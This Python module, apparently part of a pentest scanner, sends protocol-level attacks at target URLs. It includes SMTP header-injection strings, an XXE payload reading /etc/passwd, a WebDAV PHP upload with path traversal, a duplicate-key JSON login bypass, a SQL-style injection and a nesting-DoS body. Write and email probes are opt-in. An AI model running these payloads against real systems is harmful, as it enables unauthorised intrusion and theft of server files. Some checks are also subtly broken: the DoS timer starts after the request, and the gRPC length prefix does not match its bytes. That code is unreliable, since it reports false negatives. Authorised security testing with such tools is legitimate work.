#!/usr/bin/env python3
"""
protocol_attacks.py - Protocol-Level Attack Module

Covers:
- gRPC reflection abuse (list services, invoke without auth)
- WebDAV method abuse (PROPFIND, MKCOL, PUT, COPY/MOVE)
- SMTP header injection via contact/email forms
- JSONP endpoint enumeration + callback injection
- JSON interoperability bugs (duplicate keys, oversized numbers, null bytes)
- XML/JSON content-type confusion
- DNS rebinding surface identification
- HTTP/2 rapid reset DoS surface check (CVE-2023-44487)
- GraphQL over WebSocket auth bypass
- Protocol downgrade (HTTPS→HTTP stripping indicators)
- FTP / other service probing on non-standard ports
"""

import requests
import sys
import re
import socket
import json
import time
import struct
from urllib.parse import urljoin, urlparse
from typing import List, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

try:
    from modules import protocol_depth as depth
except ImportError:  # direct execution from modules/
    import protocol_depth as depth

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "protocol_attacks", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


def probe(session, url, method="GET", **kwargs):
    try:
        return session.request(method, url, verify=False, timeout=8,
                               allow_redirects=False, **kwargs)
    except Exception:
        return None


# ─────────────────────────────────────────────────────────
# gRPC Reflection
# ─────────────────────────────────────────────────────────

GRPC_PORTS = [50051, 50052, 9090, 9091, 8080, 443, 80]

# gRPC reflection request (ListServices) encoded in HTTP/2 binary
# grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo
GRPC_REFLECTION_BODY = bytes([
    0x00, 0x00, 0x00, 0x00, 0x14,  # length prefix (20 bytes), not compressed
    0x0a, 0x12,                     # field 1 (list_services), length 18
    0x6c, 0x69, 0x73, 0x74, 0x5f,  # "list_"
    0x73, 0x65, 0x72, 0x76, 0x69,  # "servi"
    0x63, 0x65, 0x73, 0x2e, 0x2e,  # "ces.."
    0x2e, 0x2e, 0x2e, 0x2e, 0x2e,  # "....."
])


def test_grpc_reflection(base_url: str, session):
    """Test for exposed gRPC reflection service."""
    print(f"\033[1;35m[*] gRPC reflection: {base_url}\033[0m")

    parsed = urlparse(base_url)
    host = parsed.hostname

    for port in GRPC_PORTS:
        grpc_url = f"https://{host}:{port}/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo"
        try:
            r = session.post(
                grpc_url,
                data=GRPC_REFLECTION_BODY,
                headers={
                    "Content-Type": "application/grpc",
                    "TE": "trailers",
                    "grpc-encoding": "identity",
                },
                verify=False, timeout=5
            )
            ct = r.headers.get("Content-Type", "")
            if "grpc" in ct or r.status_code in [200]:
                finding("HIGH",
                        f"gRPC endpoint responding on port {port}",
                        grpc_url,
                        "Test with grpc_cli or grpcurl for reflection and unauth invocation",
                        r.text[:200] if r.text else f"Status: {r.status_code}")
        except Exception:
            pass

    # Also check for gRPC-Web (HTTP/1.1 proxy)
    grpc_web_url = urljoin(base_url, "/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo")
    r = probe(session, grpc_web_url, method="POST",
              headers={"Content-Type": "application/grpc-web+proto",
                       "X-Grpc-Web": "1"},
              data=b"\x00\x00\x00\x00\x02\x0a\x00")
    if r and r.status_code not in [404, 405]:
        ct = r.headers.get("Content-Type", "")
        if "grpc" in ct:
            finding("HIGH", "gRPC-Web endpoint exposed",
                    grpc_web_url, "gRPC over HTTP/1.1 proxy", r.text[:200])


# ─────────────────────────────────────────────────────────
# WebDAV Method Abuse
# ─────────────────────────────────────────────────────────

WEBDAV_PROBE_PATHS = [
    "/", "/dav/", "/webdav/", "/files/", "/uploads/",
    "/documents/", "/share/", "/storage/",
]

WEBDAV_TEST_FILE = "/_webdav_test_{}.txt"


def test_webdav(base_url: str, session, allow_write: bool = False):
    """Test for WebDAV method support. Writes require allow_write=True."""
    print(f"\033[1;35m[*] WebDAV: {base_url}\033[0m")

    for path in WEBDAV_PROBE_PATHS:
        url = urljoin(base_url, path)

        # OPTIONS to check allowed methods
        r = probe(session, url, method="OPTIONS")
        if not r:
            continue

        allow = r.headers.get("Allow", "") + r.headers.get("DAV", "")
        if not any(x in allow for x in ["PROPFIND", "MKCOL", "PUT", "COPY"]):
            continue

        finding("MEDIUM", f"WebDAV methods enabled at {path}",
                url, f"Allow: {allow[:200]}", "")

        # PROPFIND — list directory contents
        propfind_body = """<?xml version="1.0" encoding="utf-8" ?>
<D:propfind xmlns:D="DAV:">
  <D:allprop/>
</D:propfind>"""
        r2 = probe(session, url, method="PROPFIND",
                   data=propfind_body,
                   headers={"Content-Type": "application/xml", "Depth": "1"})
        if r2 and r2.status_code in [207, 200]:
            finding("HIGH", f"WebDAV PROPFIND: directory listing at {path}",
                    url, "Directory contents exposed via PROPFIND", r2.text[:400])

        # MKCOL — create directory (state-changing, opt-in only)
        import uuid
        if allow_write:
            test_dir = f"/_wdtest_{uuid.uuid4().hex[:8]}/"
            mkcol_url = urljoin(base_url, test_dir)
            r3 = probe(session, mkcol_url, method="MKCOL")
            if r3 and r3.status_code in [201]:
                finding("HIGH", "WebDAV MKCOL: directory creation allowed",
                        mkcol_url, "MKCOL returned 201 Created", "")
                # Try to upload a file
                test_file_url = urljoin(base_url, test_dir + "test.php")
                r4 = probe(session, test_file_url, method="PUT",
                           data=b"<?php phpinfo(); ?>",
                           headers={"Content-Type": "application/octet-stream"})
                if r4 and r4.status_code in [200, 201, 204]:
                    finding("CRITICAL",
                            "WebDAV PUT: PHP file upload via MKCOL+PUT",
                            test_file_url, "PUT of .php file succeeded", "")

        # COPY / MOVE traversal (state-changing, opt-in only)
        if allow_write:
            for method in ["COPY", "MOVE"]:
                r5 = probe(session, url, method=method,
                           headers={"Destination": urljoin(base_url, "/../../../tmp/traversal"),
                                    "Depth": "infinity"})
                if r5 and r5.status_code in [201, 204]:
                    finding("HIGH", f"WebDAV {method}: path traversal in Destination header",
                            url, f"{method} with /../ Destination", "")


# ─────────────────────────────────────────────────────────
# SMTP Injection via Contact Forms
# ─────────────────────────────────────────────────────────

CONTACT_FORM_PATHS = [
    "/contact", "/contact-us", "/api/contact",
    "/support", "/api/support", "/feedback",
    "/api/feedback", "/api/email", "/send-email",
    "/api/send", "/newsletter",
]

SMTP_INJECTION_PAYLOADS = [
    # Header injection via email field
    "attacker@evil.com\r\nCC: victim@example.com",
    "attacker@evil.com\r\nBCC: victim@example.com",
    "attacker@evil.com\nCC: victim@example.com",
    "attacker@evil.com%0d%0aCC: victim@example.com",
    "attacker@evil.com%0ATo: victim@example.com",
    # Subject injection
    "Test Subject\r\nX-Injected: header",
    "Test\nTo: attacker@evil.com",
]


def test_smtp_injection(base_url: str, session, allow_email: bool = False):
    """Test contact forms for SMTP header injection.

    Opt-in only, and recipients use the reserved ``.invalid`` TLD so no real
    third party can receive test mail.
    """
    if not allow_email:
        print(f"\033[1;35m[*] SMTP injection skipped (opt-in): {base_url}\033[0m")
        return
    print(f"\033[1;35m[*] SMTP injection: {base_url}\033[0m")

    for path in CONTACT_FORM_PATHS:
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200, 405]:
            continue

        for payload in SMTP_INJECTION_PAYLOADS[:3]:
            payload = payload.replace("victim@example.com", "probe@example.invalid")
            payload = payload.replace("attacker@evil.com", "probe@example.invalid")
            # Try as form fields
            for field_set in [
                {"email": payload, "name": "Test", "message": "Test message"},
                {"from": payload, "subject": "Test", "body": "Test"},
                {"reply_to": payload, "message": "Test"},
            ]:
                r2 = probe(session, url, method="POST", data=field_set)
                if r2 and r2.status_code in [200, 201]:
                    if any(x in r2.text.lower() for x in
                           ["sent", "success", "thank", "received"]):
                        finding("HIGH",
                                f"SMTP injection: form accepted at {path}",
                                url,
                                f"payload={payload[:60]}",
                                r2.text[:300])
                        break
                # Try JSON
                r3 = probe(session, url, method="POST",
                           json=field_set,
                           headers={"Content-Type": "application/json"})
                if r3 and r3.status_code in [200, 201]:
                    if any(x in r3.text.lower() for x in ["sent", "success"]):
                        finding("HIGH",
                                f"SMTP injection: JSON form accepted at {path}",
                                url, f"payload={payload[:60]}", r3.text[:200])


# ─────────────────────────────────────────────────────────
# JSONP Enumeration + Callback Injection
# ─────────────────────────────────────────────────────────

JSONP_INDICATORS = [
    re.compile(r'callback\s*\(', re.IGNORECASE),
    re.compile(r'[a-zA-Z_$][a-zA-Z0-9_$]*\s*\(\s*\{'),
    re.compile(r'[a-zA-Z_$][a-zA-Z0-9_$]*\s*\(\s*\['),
]

JSONP_PATHS = [
    "/api/user", "/api/profile", "/api/account",
    "/api/data", "/api/search", "/api/list",
    "/api/v1/user", "/api/v2/user",
    "/user.js", "/profile.js",
]


def test_jsonp(base_url: str, session):
    """Test for JSONP endpoints that allow arbitrary callback names."""
    print(f"\033[1;35m[*] JSONP: {base_url}\033[0m")

    callback_names = ["callback", "cb", "jsonp", "fn", "func", "_jqjsp"]
    attacker_callback = "evil_callback_injection"

    for path in JSONP_PATHS:
        url = urljoin(base_url, path)

        for cb_param in callback_names:
            # Test with attacker-controlled callback name
            r = probe(session, f"{url}?{cb_param}={attacker_callback}")
            if not r or r.status_code not in [200]:
                continue

            body = r.text
            # Check if our callback name appears in the response
            if attacker_callback in body:
                ct = r.headers.get("Content-Type", "")
                finding("HIGH",
                        f"JSONP endpoint: arbitrary callback injection at {path}",
                        f"{url}?{cb_param}={attacker_callback}",
                        f"Content-Type: {ct} — attacker controls callback name",
                        body[:300])

            # Check if endpoint responds with JSONP even without callback param
            for indicator in JSONP_INDICATORS:
                if indicator.search(body):
                    finding("MEDIUM", f"JSONP pattern in response at {path}",
                            url, "Response wraps JSON in function call",
                            body[:200])
                    break


# ─────────────────────────────────────────────────────────
# JSON Interoperability Bugs
# ─────────────────────────────────────────────────────────

JSON_INTEROP_PAYLOADS = [
    # Duplicate keys — different parsers take different values
    ('{"username":"admin","password":"wrong","username":"attacker"}',
     "Duplicate key — backend may take first, auth check takes second"),
    # Oversized number — integer overflow/NaN
    ('{"amount":999999999999999999999999999999}',
     "Oversized number — integer overflow risk"),
    # Null byte in string
    ('{"username":"admin\\u0000evil"}',
     "Null byte in JSON string — may truncate at null"),
    # Unicode normalization confusion
    ('{"username":"\\u0041dmin"}',
     "Unicode normalization — \\u0041='A' may bypass case check"),
    # JSON type confusion (number as string)
    ('{"id":"1 OR 1=1"}',
     "String where integer expected"),
    # Deeply nested object (DoS)
    ('{"a":' * 50 + '{}' + '}' * 50,
     "50-level deep nesting — parser DoS"),
]

JSON_ENDPOINTS = [
    "/api/login", "/api/auth/login", "/api/users",
    "/api/register", "/api/transfer", "/api/payment",
]


def test_json_interop(base_url: str, session):
    """Test JSON parsing edge cases at API endpoints."""
    print(f"\033[1;35m[*] JSON interop bugs: {base_url}\033[0m")

    for path in JSON_ENDPOINTS:
        url = urljoin(base_url, path)
        # Quick probe
        r = probe(session, url, method="POST",
                  data='{"test":1}',
                  headers={"Content-Type": "application/json"})
        if not r or r.status_code not in [200, 201, 400, 401, 422]:
            continue

        for payload, desc in JSON_INTEROP_PAYLOADS:
            try:
                r2 = session.post(url, data=payload,
                                  headers={"Content-Type": "application/json"},
                                  verify=False, timeout=8)
                body = r2.text.lower()

                # Success on login with duplicate key?
                if "login" in path and r2.status_code in [200, 201]:
                    if any(x in body for x in ["token", "session", "dashboard"]):
                        finding("CRITICAL",
                                f"JSON interop bug: authenticated via {desc}",
                                url, payload[:100], r2.text[:300])

                # Oversized number causing error?
                elif "overflow" in desc and r2.status_code == 500:
                    finding("MEDIUM", f"JSON number overflow causes 500: {path}",
                            url, payload[:100], r2.text[:200])

                # Nesting DoS
                elif "nesting" in desc:
                    t0 = time.time()
                    # Already sent above, just check timing
                    elapsed = time.time() - t0
                    if elapsed > 3:
                        finding("MEDIUM", f"Deep JSON nesting causes delay (DoS): {path}",
                                url, f"50-level nesting, {elapsed:.1f}s", "")

            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Content-Type Confusion (XML where JSON expected)
# ─────────────────────────────────────────────────────────

XML_EQUIV_PAYLOAD = """<?xml version="1.0" encoding="UTF-8"?>
<root>
  <username>admin</username>
  <password>admin</password>
</root>"""

XXE_IN_CONFUSION = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>
  <username>&xxe;</username>
  <password>test</password>
</root>"""


def test_content_type_confusion(base_url: str, session):
    """Test if JSON endpoints accept XML (and vice versa)."""
    print(f"\033[1;35m[*] Content-type confusion: {base_url}\033[0m")

    json_endpoints = [
        "/api/login", "/api/auth/login", "/api/register",
        "/api/users", "/api/profile",
    ]

    for path in json_endpoints:
        url = urljoin(base_url, path)

        # Try XML at JSON endpoint
        r = probe(session, url, method="POST",
                  data=XML_EQUIV_PAYLOAD,
                  headers={"Content-Type": "application/xml"})
        if r and r.status_code not in [404, 415]:
            body = r.text
            if any(x in body.lower() for x in ["token", "session", "success", "user"]):
                finding("HIGH",
                        f"Content-type confusion: XML accepted at JSON endpoint {path}",
                        url, "application/xml accepted where JSON expected", body[:300])

            # Now try with XXE
            r2 = probe(session, url, method="POST",
                       data=XXE_IN_CONFUSION,
                       headers={"Content-Type": "application/xml"})
            if r2 and r2.status_code not in [404, 415]:
                if re.search(r"root:.*:0:0", r2.text or ""):
                    finding("CRITICAL",
                            f"XXE via content-type confusion at {path}",
                            url, "XML with XXE entity accepted", r2.text[:500])
                elif r2.status_code in [200, 201]:
                    finding("MEDIUM",
                            f"XML with XXE entity not rejected at {path}",
                            url, "Test XXE manually", r2.text[:200])

        # Try text/plain at JSON endpoint
        r3 = probe(session, url, method="POST",
                   data='{"username":"test","password":"test"}',
                   headers={"Content-Type": "text/plain"})
        if r3 and r3.status_code not in [404, 415, 400]:
            finding("LOW",
                    f"text/plain accepted at JSON endpoint {path}",
                    url, "Content-Type validation may be absent", r3.text[:200])


# ─────────────────────────────────────────────────────────
# HTTP/2 Rapid Reset Surface Check
# ─────────────────────────────────────────────────────────

def test_http2_rapid_reset_surface(base_url: str, session):
    """
    Check if target supports HTTP/2 (surface for CVE-2023-44487 rapid reset).
    Does NOT actually send rapid reset frames — identifies the attack surface.
    """
    print(f"\033[1;35m[*] HTTP/2 rapid reset surface: {base_url}\033[0m")

    parsed = urlparse(base_url)
    host = parsed.hostname
    port = parsed.port or 443

    if not base_url.startswith("https"):
        return

    try:
        import ssl
        ctx = ssl.create_default_context()
        ctx.set_alpn_protocols(["h2", "http/1.1"])
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

        with socket.create_connection((host, port), timeout=5) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                proto = ssock.selected_alpn_protocol()
                if proto == "h2":
                    print("   [i] HTTP/2 negotiated (rapid-reset surface; "
                          "verify CVE-2023-44487 patch level)")
    except Exception as e:
        pass


# ─────────────────────────────────────────────────────────
# DNS Rebinding Surface
# ─────────────────────────────────────────────────────────

def test_dns_rebinding_surface(base_url: str, session):
    """
    Identify DNS rebinding risk indicators:
    - Single-IP responses with very low TTL
    - Missing Host header validation
    - Internal services accepting external Host headers
    """
    print(f"\033[1;35m[*] DNS rebinding surface: {base_url}\033[0m")

    parsed = urlparse(base_url)
    host = parsed.hostname

    # Check if server responds to arbitrary Host headers
    test_hosts = ["localhost", "127.0.0.1", "169.254.169.254", "internal.service"]
    for test_host in test_hosts:
        r = probe(session, base_url,
                  headers={"Host": test_host})
        if r and r.status_code == 200:
            finding("MEDIUM",
                    f"Server responds to arbitrary Host header: {test_host}",
                    base_url,
                    "No Host header validation — DNS rebinding risk",
                    f"Host: {test_host} → HTTP 200")

    # A low DNS TTL alone is not a rebinding vulnerability (CDNs commonly use
    # 5-30s). Require actual Host-header acceptance (checked above) before
    # treating rebinding as a risk. dnspython not available or query failed


# ─────────────────────────────────────────────────────────
# Protocol Downgrade Detection
# ─────────────────────────────────────────────────────────

def test_https_downgrade(base_url: str, session):
    """Check for HTTPS stripping / missing HSTS."""
    print(f"\033[1;35m[*] HTTPS downgrade: {base_url}\033[0m")

    # Check HSTS header
    r = probe(session, base_url)
    if r:
        hsts = r.headers.get("Strict-Transport-Security", "")
        if not hsts:
            finding("MEDIUM",
                    "Missing HSTS header — HTTPS stripping possible",
                    base_url,
                    "No Strict-Transport-Security header",
                    "")
        elif "max-age=0" in hsts:
            finding("HIGH",
                    "HSTS max-age=0 — HSTS disabled",
                    base_url, f"HSTS: {hsts}", "")
        elif "includeSubDomains" not in hsts:
            finding("LOW",
                    "HSTS missing includeSubDomains",
                    base_url, f"HSTS: {hsts}", "")

    # Check if HTTP version redirects to HTTPS or serves content
    if base_url.startswith("https://"):
        http_url = base_url.replace("https://", "http://", 1)
        r2 = probe(session, http_url)
        if r2:
            if r2.status_code == 200:
                finding("HIGH",
                        "HTTP serves content without redirecting to HTTPS",
                        http_url, "Site accessible over plain HTTP", r2.text[:200])
            elif r2.status_code in [301, 302]:
                loc = r2.headers.get("Location", "")
                if loc.startswith("http://"):
                    finding("HIGH",
                            "HTTPS redirect goes to HTTP (not HTTPS)",
                            http_url, f"Redirect Location: {loc}", "")


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, protocol=None, **_):
    FINDINGS.clear()
    depth.FINDINGS.clear()
    config = protocol if isinstance(protocol, dict) else {}
    allow_write = bool(config.get("allow_write"))
    allow_email = bool(config.get("allow_email"))
    grpc_ports = config.get("grpc_ports")

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] Protocol Attacks → {base_url}\033[0m")
        # Real framing: correct reflection request over HTTP/2 and gRPC-Web.
        depth.test_grpc_web(base_url, session)
        depth.test_grpc_h2(base_url, grpc_ports)
        # Read-only WebDAV; write probes only with explicit config.
        depth.probe_webdav_authz(base_url, session, allow_write=allow_write)
        # Opt-in form probe; reserved .invalid recipients only.
        depth.probe_smtp_injection(base_url, session, allow_email=allow_email)
        depth.probe_http2_surface(base_url, session)

        test_jsonp(base_url, session)
        test_json_interop(base_url, session)
        test_content_type_confusion(base_url, session)
        test_dns_rebinding_surface(base_url, session)
        test_https_downgrade(base_url, session)

    for item in depth.FINDINGS:
        finding(item.get("severity", "INFO"), item.get("title", ""),
                item.get("url", ""), item.get("detail", ""),
                item.get("evidence", ""))
    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
